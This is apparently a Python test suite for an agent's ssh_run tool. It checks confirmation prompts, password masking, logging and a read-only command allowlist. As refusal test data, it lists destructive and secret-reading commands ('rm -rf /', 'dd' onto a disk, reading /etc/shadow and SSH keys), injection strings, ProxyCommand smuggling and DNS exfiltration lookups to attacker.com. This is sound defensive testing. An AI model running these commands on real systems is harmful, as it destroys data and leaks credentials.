"""
Tests for the ssh_run tool and the devices lines in notes.md.
Run with: .venv/bin/python tests/test_ssh_tool.py

Uses fake `ssh` and `sshpass` programs on a temporary PATH, a temporary notes.md, workspace and logs; it never
connects to anything and never touches the real notes.md, .env or logs/.
"""

import os
import json
import re
import stat
import sys
import tempfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

import generic_tools as g  # noqa: E402
import web  # noqa: E402
import secret_store  # noqa: E402

tmp = Path(tempfile.mkdtemp())
g.NOTES = tmp / "notes.md"
secret_store.PATH = tmp / ".env"  # not the real one: its saved names would also mask the password
g.LOG_DIR = tmp / "logs"
g.WORKSPACE = tmp / "workspace"
g.WORKSPACE.mkdir()
bin_dir = tmp / "bin"
bin_dir.mkdir()
record = tmp / "record.txt"
PW = "hunter2-router"


def check(name: str, cond: bool) -> None:
    print(f"{'PASS' if cond else 'FAIL'}  {name}")
    if not cond:
        check.failed += 1


check.failed = 0


def make_bin(name: str, body: str) -> None:
    f = bin_dir / name
    f.write_text("#!/bin/sh\n" + body)
    f.chmod(f.stat().st_mode | stat.S_IEXEC)


# sshpass -e ssh ...: record what it was given, then run the real command line with the -e dropped.
make_bin("sshpass", f'echo "sshpass argv: $@" >> {record}\necho "sshpass SSHPASS: $SSHPASS" >> {record}\nshift\nexec "$@"\n')
# ssh: record argv, leak the password on purpose into stdout, fail when asked to.
make_bin("ssh", f'echo "ssh argv: $@" >> {record}\n'
                'for last; do :; done\n'
                'if [ "$last" = "fail" ]; then echo "Permission denied" >&2; exit 255; fi\n'
                'echo "up 3 days; login was $SSHPASS"\n')
os.environ["PATH"] = f"{bin_dir}:{os.environ['PATH']}"

prompts: list[str] = []
answer = {"v": True}
g.CONFIRM = lambda desc: (prompts.append(desc), answer["v"])[1]

os.environ["ROUTER_PASS"] = PW

# --- parsing --------------------------------------------------------------------------

g.NOTES.write_text("""# notes
- radarr: http://192.168.1.30:7878 | key_env=RADARR_API_KEY
  a service
- router: ssh admin@192.168.1.1 | pass_env=ROUTER_PASS | port=2222
  home router
- nas: ssh pi@nas.local
- bad1: ssh -oProxyCommand=x@host
- bad2: ssh user@-oProxyCommand
- bad3: ssh user@host name | pass_env=lower
- bad4: ssh user@host | port=99999
""")
d = g.devices()
check("a device line is parsed", d["router"] == {"user": "admin", "host": "192.168.1.1", "pass_env": "ROUTER_PASS", "port": "2222"})
check("a device without pass_env logs in with a key", d["nas"] == {"user": "pi", "host": "nas.local"})
check("a service line is not a device and a device line is not a service", "radarr" not in d and "router" not in g.services())
check("an option cannot be smuggled in through the user or host", "bad1" not in d and "bad2" not in d and "bad3" not in d)
check("a bad variable name or port is dropped, the device stays", d.get("bad4") == {"user": "user", "host": "host"})

# --- offered only when there is a device ------------------------------------------------

before = [t.name for t in g.GENERIC_TOOLS if t is not g.ssh_run]
check("with a device, apply_devices offers ssh_run", g.apply_devices() is True and g.ssh_run in g.GENERIC_TOOLS)
check("offering it twice adds it once", g.apply_devices() and g.GENERIC_TOOLS.count(g.ssh_run) == 1)
g.NOTES.write_text("# notes\n- radarr: http://h:1\n")
check("with no device it is removed again", g.apply_devices() is False and g.ssh_run not in g.GENERIC_TOOLS)
check("and the other tools are exactly as before", [t.name for t in g.GENERIC_TOOLS] == before)
g.NOTES.unlink()
check("with no notes.md at all it is not offered", g.apply_devices() is False and g.ssh_run not in g.GENERIC_TOOLS)

# --- running it ---------------------------------------------------------------------------

g.NOTES.write_text("- router: ssh admin@192.168.1.1 | pass_env=ROUTER_PASS | port=2222\n- nas: ssh pi@nas.local\n")
g.start_log("m", "check the router")
out = g.ssh_run("router", "uptime")
rec = record.read_text()
check("the user is asked first, with the device, login and command but no password",
      len(prompts) == 1 and "router" in prompts[0] and "admin@192.168.1.1" in prompts[0] and "uptime" in prompts[0]
      and PW not in prompts[0])
check("it goes through sshpass -e and ssh with the destination, port and command as separate arguments",
      "sshpass argv: -e ssh" in rec and "-p 2222 admin@192.168.1.1 uptime" in rec)
check("the password is in sshpass's environment only, on no command line", f"SSHPASS: {PW}" in rec
      and all(PW not in line for line in rec.splitlines() if "argv" in line))
check("it asks for the host key on first contact and gives up after one password try",
      "StrictHostKeyChecking=accept-new" in rec and "NumberOfPasswordPrompts=1" in rec and "ConnectTimeout=10" in rec)
check("the result shows the exit code and output", "exit code 0" in out and "up 3 days" in out)
check("the password is masked even when the device echoes it back", PW not in out and "[REDACTED]" in out)
logs = "".join(f.read_text() for f in g.LOG_DIR.glob("*.jsonl"))
check("the run log has the ssh entry and never the password", '"kind": "ssh"' in logs and PW not in logs)
check("the outcome is recorded for the harness summary", any("ssh router exit 0: uptime" in a for a in g.ACTIONS))

record.write_text("")
out = g.ssh_run("router", "fail")
check("a failed login is reported with its exit code and message", "exit code 255" in out and "Permission denied" in out)

answer["v"] = False
record.write_text("")
out = g.ssh_run("router", "reboot")
check("a declined command is not run", out == g.DECLINED and record.read_text() == "")
answer["v"] = True

prompts.clear()
record.write_text("")
g.ssh_run("nas", "df -h")
rec = record.read_text()
check("a device with no pass_env uses ssh alone, in batch mode, with no sshpass",
      "sshpass" not in rec and "BatchMode=yes" in rec and "pi@nas.local df -h" in rec)

prompts.clear()
check("an unknown device is refused with the known names, without asking",
      "unknown device" in g.ssh_run("printer", "ls") and "router" in g.ssh_run("printer", "ls") and not prompts)
check("an empty or huge command is refused without asking",
      g.ssh_run("router", "  ").startswith("ERROR") and g.ssh_run("router", "x" * 2001).startswith("ERROR") and not prompts)
del os.environ["ROUTER_PASS"]
check("a missing password variable is an error that points to Settings > Secrets and asks nothing",
      "ROUTER_PASS is not set" in g.ssh_run("router", "uptime") and "Secrets" in g.ssh_run("router", "uptime") and not prompts)
os.environ["ROUTER_PASS"] = PW
os.environ["PATH"] = str(tmp / "empty")
check("a missing sshpass is an error and asks nothing", "sshpass is not installed" in g.ssh_run("router", "uptime") and not prompts)

# --- the read-only allowlist for a device marked readonly=diag (#122) ---------------------------------

import remote_readonly as rro  # noqa: E402

os.environ["PATH"] = f"{bin_dir}:/usr/bin:/bin"
os.environ["ROUTER_PASS"] = PW
ALLOWED = [
    "uptime", "df -h", "df -i /var", "free -h", "uname -a", "lsblk -f", "ps aux --sort=-%mem | head -n 10",
    "systemctl status nginx", "systemctl --failed", "systemctl list-units --failed --no-pager", "systemctl is-active ssh",
    "journalctl -u nginx -n 50", "journalctl -p err -b", "journalctl --since=today -p err --no-pager", "journalctl -b -p err | tail -n 30",
    "journalctl -u ssh | grep -i fail", "dmesg -T | tail -n 40", "dmesg --level=err,warn", "smartctl -H /dev/sda",
    "smartctl -a /dev/nvme0n1", "ip -br a", "ip route", "ss -tulpn", "cat /etc/resolv.conf", "cat /proc/meminfo", "resolvectl status",
    "nslookup example.com", "dig example.com A", "getent hosts example.com", "ping -c 3 10.0.0.1", "ping -c 2 nas.local", "dig NAS.local A", "nslookup 10.0.0.1 nas.local", "top -bn1 | head -n 15",
    "du -sh /var/log", "du -h --max-depth=1 /var", "journalctl --disk-usage", "mount", "date",
]
REFUSED = {
    "a verb that changes state": ["systemctl restart nginx", "systemctl stop nginx", "systemctl start x", "systemctl enable x", "systemctl disable x",
                                  "systemctl mask x", "systemctl daemon-reload", "systemctl kill x", "systemctl reboot", "systemctl poweroff",
                                  "systemctl isolate rescue", "systemctl edit x", "systemctl --failed restart x", "systemctl show nginx"],
    "an option that writes": ["journalctl --vacuum-size=1M", "journalctl --vacuum-time=1d", "journalctl --rotate", "journalctl --flush",
                              "journalctl --sync", "journalctl --update-catalog", "dmesg -c", "dmesg -C", "dmesg -D", "dmesg -E", "dmesg -n 1",
                              "smartctl -t long /dev/sda", "smartctl -s off /dev/sda", "smartctl -X /dev/sda", "ss -K", "ip link set eth0 down",
                              "ip addr add 10.0.0.9/24 dev eth0", "ip route flush all", "ip neigh flush all", "dig -f /etc/shadow",
                              "du --exclude-from=/etc/shadow /", "ping -c 3 -f 10.0.0.1", "ping -c 9999 10.0.0.1"],
    "a command that never ends": ["journalctl -f", "dmesg -w", "top", "ping 10.0.0.1", "tail -f /var/log/syslog"],
    "joining or redirecting commands": ["uptime; id", "uptime && id", "uptime || id", "uptime | sh", "uptime | bash", "df -h > /tmp/x",
                                        "df -h >> /tmp/x", "df -h < /etc/passwd", "uptime & id", "journalctl | tee /tmp/x", "uptime|tail -n 1",
                                        "uptime |tail -n 1", "journalctl -b | tail -n 5 | tail -n 5 | tail -n 5"],
    "a substitution, quote, glob or escape": ["uptime $(id)", "uptime `id`", "echo ${HOME}", "journalctl -u 'a b'", 'journalctl --since="1 hour ago"',
                                             "ls /var/log/*", "df -h \\x", "uptime\nid", "uptime\tid", "cat /etc/pass*"],
    "an environment assignment, sudo or a path to the command": ["FOO=1 uptime", "sudo journalctl", "sudo uptime", "/usr/bin/uptime",
                                                              "env uptime", "nohup uptime", "exec uptime"],
    "a file that may hold a secret": ["cat /etc/shadow", "cat ~/.ssh/id_rsa", "cat /root/.bash_history", "cat /etc/passwd", "cat /etc/ssh/sshd_config",
                                      "journalctl | grep -f /etc/shadow", "journalctl | tail -n 3 /etc/shadow", "grep root /etc/shadow", "getent passwd"],
    "a command that is not on the list": ["rm -rf /", "kill 1", "reboot", "shutdown now", "apt upgrade", "chmod 777 /", "find / -exec rm {} +",
                                          "find / -name x", "dd if=/dev/zero of=/dev/sda", "curl http://x", "wget http://x", "python3 -c 1", "ls", ""],
    "odd spacing": ["df  -h", " uptime", "uptime ", "journalctl -u  nginx", "|", "| tail -n 3", "uptime |"],
    "an option value that is another option": ["journalctl -u -f", "journalctl -n -f", "journalctl -u nginx -u ssh", "systemctl status -f"],
}
for _good in ALLOWED:
    if not rro.is_read_only(_good, ["nas.local"]):
        print("  not allowed:", repr(_good))
check("every listed diagnostic command is allowed", all(rro.is_read_only(c, ["nas.local"]) for c in ALLOWED))
# Lookups send their name to a name server, so a name that is not an IP, in notes.md or example.com asks (#193).
for _c in ["dig secret123.attacker.com TXT", "nslookup secret.attacker.com", "getent hosts a.b.c", "ping -c 1 x.attacker.com",
           "nslookup 10.0.0.1 attacker.com", "dig example.com.attacker.com", "dig nas.local.attacker.com A"]:
    check(f"a lookup of an unlisted name asks: {_c}", not rro.is_read_only(_c, ["nas.local"]) and not rro.is_read_only(_c))
check("a lookup of an IP runs without a notes.md entry", rro.is_read_only("ping -c 1 192.168.1.1") and rro.is_read_only("dig 1.1.1.1 A"))
# The shipped triage skill must work in a scheduled run, where anything off the list is declined (#124).
SKILL = (Path(__file__).parent.parent / "skills" / "linux-triage.md").read_text()
STEPS = SKILL.split("Rules:")[0]
COMMANDS = [c.replace("UNIT", "nginx").replace("DISK", "sda") for c in re.findall(r"`([^`]+)`", STEPS)
            if c.split()[0] in ("systemctl", "journalctl", "df", "free", "lsblk", "smartctl", "cat", "ip", "nslookup")]
check("the triage skill's commands are found", len(COMMANDS) >= 12)
check("every command in the triage skill runs without asking on a readonly=diag device",
      [c for c in COMMANDS if not rro.is_read_only(c)] == [])
for _why, _cmds in REFUSED.items():
    _leaked = [c for c in _cmds if rro.is_read_only(c)]
    if _leaked:
        print("  leaked:", _leaked)
    check(f"refused: {_why}", not _leaked)
check("a very long command is refused", not rro.is_read_only("uptime " + "x" * 400))
check("a non-string is refused", not rro.is_read_only(None) and not rro.is_read_only(["uptime"]))

g.NOTES.write_text("- plain: ssh pi@10.0.0.2\n- diag: ssh pi@10.0.0.3 | readonly=diag\n- odd: ssh pi@10.0.0.4 | readonly=all\n"
                   "- both: ssh pi@10.0.0.5 | pass_env=ROUTER_PASS | readonly=diag\n")
dv = g.devices()
check("readonly=diag is read from the device line; the plain device has no such flag",
      dv["diag"].get("readonly") is True and "readonly" not in dv["plain"])
check("any other value of readonly is ignored", "readonly" not in dv["odd"])
check("readonly keeps the password login", dv["both"]["pass_env"] == "ROUTER_PASS" and dv["both"]["readonly"] is True)

prompts.clear()
answer["v"] = True
record.write_text("")
g.ACTIONS.clear()
check("off by default: an allowlisted command on a device without the mark still asks", "up 3 days" in g.ssh_run("plain", "uptime") and len(prompts) == 1)
prompts.clear()
g.ACTIONS.clear()
out = g.ssh_run("diag", "uptime")
check("on a marked device an allowlisted command runs without asking", "up 3 days" in out and not prompts)
check("the command still reaches ssh as one argument", "pi@10.0.0.3 uptime" in record.read_text())
check("a read-only run is not listed as a change", not g.ACTIONS)
g.ssh_run("diag", "journalctl -b -p err | tail -n 30")
check("an allowlisted pipe into a filter runs without asking", not prompts)
for _cmd in ("systemctl restart nginx", "journalctl --vacuum-size=1M", "uptime; id", "rm -rf /tmp/x", "df -h > /tmp/x", "cat /etc/shadow"):
    prompts.clear()
    g.ssh_run("diag", _cmd)
    check(f"on a marked device {_cmd!r} still asks", len(prompts) == 1 and _cmd in prompts[0])
prompts.clear()
answer["v"] = False
record.write_text("")
check("a command that still asks and is declined is not run", "DECLINED" in g.ssh_run("diag", "systemctl restart nginx") and record.read_text() == "")

# What ran without asking is listed under the answer, so a claimed check can be told from a real one (#166).
g.ACTIONS.clear()
g.RAN.clear()
g.ssh_run("diag", "uptime")
g.ssh_run("diag", "df -h")
check("read-only commands are listed with their exit codes, and are not counted as changes",
      g.RAN == ["diag: uptime (exit 0)", "diag: df -h (exit 0)"] and g.ACTIONS == [])
report = g.harness_report(g.ACTIONS, g.RAN)
check("the report says nothing changed and then lists the commands",
      report == "[Harness says]\n  no changes made\n  read-only commands run (2):\n    diag: uptime (exit 0)\n    diag: df -h (exit 0)")
g.ssh_run("diag", "systemctl restart nginx")
check("a command that asked and was declined is not listed as run", len(g.RAN) == 2)
check("without read-only commands the report is as before", g.harness_report([], []) == "[Harness says]\n  no changes made")
run_log = g.NOTES.parent / "run.jsonl"
run_log.write_text(json.dumps({"kind": "start", "prompt": "check"}) + "\n")
g._log_file, saved_log = run_log, g._log_file
g.log_final("all fine")
g._log_file = saved_log
check("a past run on the web page shows the same list", web._run_detail(run_log)["outcome"] == g.harness_report(g.ACTIONS, g.RAN))
answer["v"] = True
g.ACTIONS.clear()
prompts.clear()
g.ssh_run("diag", "systemctl restart nginx")
check("a command that asked is listed as an action, as before", any("systemctl restart nginx" in a for a in g.ACTIONS))
unattended_before = g.UNATTENDED
g.UNATTENDED = True
g.CONFIRM = lambda desc: (_ for _ in ()).throw(AssertionError("an unattended run must not be asked"))
try:
    prompts.clear()
    check("an unattended run can use an allowlisted command", "up 3 days" in g.ssh_run("diag", "uptime"))
    g.CONFIRM = lambda desc: (prompts.append(desc), False)[1]
    check("an unattended run is still declined for anything else", "DECLINED" in g.ssh_run("diag", "systemctl restart nginx"))
    check("an unattended run on a device without the mark is declined even for an allowlisted command",
          "DECLINED" in g.ssh_run("plain", "uptime"))
finally:
    g.UNATTENDED = unattended_before
    g.CONFIRM = lambda desc: (prompts.append(desc), answer["v"])[1]
logs = "".join(f.read_text() for f in g.LOG_DIR.glob("*.jsonl"))
check("the run log marks which ssh commands needed no approval", '"read_only": true' in logs)

# --- masking in general ---------------------------------------------------------------------

check("a device password is masked in any tool output, not only ssh_run", g._redact(f"x {PW} y") == "x [REDACTED] y")

print(f"\n{check.failed} failed")
sys.exit(1 if check.failed else 0)
